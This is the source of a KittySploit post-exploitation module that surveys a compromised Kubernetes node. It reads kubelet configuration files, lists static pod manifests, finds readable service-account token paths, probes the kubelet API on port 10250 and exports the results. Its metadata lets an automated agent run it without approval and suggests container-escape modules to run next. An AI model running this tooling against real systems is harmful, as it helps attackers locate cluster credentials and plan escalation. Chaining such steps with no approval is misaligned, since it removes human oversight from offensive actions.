#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Enumerate Kubernetes node signals: kubelet, containerd, static pods, cloud SA tokens."""

from __future__ import annotations

import json
from typing import Any, Dict, List

from kittysploit import *
from lib.post.linux.session import LinuxSessionMixin
from lib.post.linux.system import System


class Module(Post, System, LinuxSessionMixin):
    __info__ = {
        "name": "Linux Kubernetes Node Surface",
        "description": (
            "On a cluster node, summarize kubelet config, static pod manifests, "
            "container runtime sockets, and projected service-account token paths."
        ),
        "platform": Platform.LINUX,
        "author": "KittySploit Team",
        "session_type": [SessionType.SHELL, SessionType.SSH, SessionType.METERPRETER],
        "tags": ["kubernetes", "kubelet", "node", "linux", "gather"],
        "agent": {
            "risk": "passive",
            "approval_required": False,
            "chain": {
                "suggested_followups": [
                    "post/docker/gather/socket_surface",
                    "post/shell/linux/gather/container_escape_check",
                    "post/kubernetes/gather/whoami",
                ],
            },
        },
    }

    export_json = OptString("", "Optional JSON export", False)

    def _sh(self, cmd: str) -> str:
        try:
            return (self.linux_execute(cmd) or "").strip()
        except Exception:
            return ""

    def run(self):
        print_info("=" * 80)
        print_status("Kubernetes node surface")

        checks: Dict[str, Any] = {}

        kubelet = self._sh("pgrep -a kubelet 2>/dev/null | head -n 2")
        checks["kubelet_process"] = kubelet or ""
        if kubelet:
            print_success("kubelet process visible")
        else:
            print_info("kubelet process not listed (may not be a node)")

        config_paths = (
            "/var/lib/kubelet/config.yaml",
            "/etc/kubernetes/kubelet.conf",
            "/var/lib/kubelet/kubeadm-flags.env",
        )
        for path in config_paths:
            snippet = self._sh(f"test -r {path} && head -n 25 {path} 2>/dev/null")
            if snippet:
                checks[path] = snippet[:1200]
                print_info(f"  found {path}")

        static_pods = self._sh(
            "ls -1 /etc/kubernetes/manifests/*.yaml /var/lib/kubelet/manifests/*.yaml 2>/dev/null | head -n 12"
        )
        checks["static_pod_manifests"] = static_pods.splitlines() if static_pods else []
        if static_pods:
            print_warning(f"Static pod manifests: {len(checks['static_pod_manifests'])}")

        token_paths = self._sh(
            "find /var/run/secrets -maxdepth 4 -name token -readable 2>/dev/null | head -n 10"
        )
        checks["token_paths"] = token_paths.splitlines() if token_paths else []

        sa_role = self._sh(
            "curl -sS -m 2 -k https://127.0.0.1:10250/pods 2>/dev/null | head -c 200"
        )
        checks["kubelet_readonly_preview"] = "forbidden" not in sa_role.lower() and bool(sa_role)
        if sa_role:
            hint = "data returned" if len(sa_role) > 20 else "probe only"
            print_info(f"  kubelet :10250 probe: {hint}")

        print_success("Node surface scan complete")
        if self.export_json:
            path = str(self.export_json).lstrip("/")
            if self.write_out_dir(path, json.dumps(checks, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(path)}")

        return self.module_result(success=True, data=checks)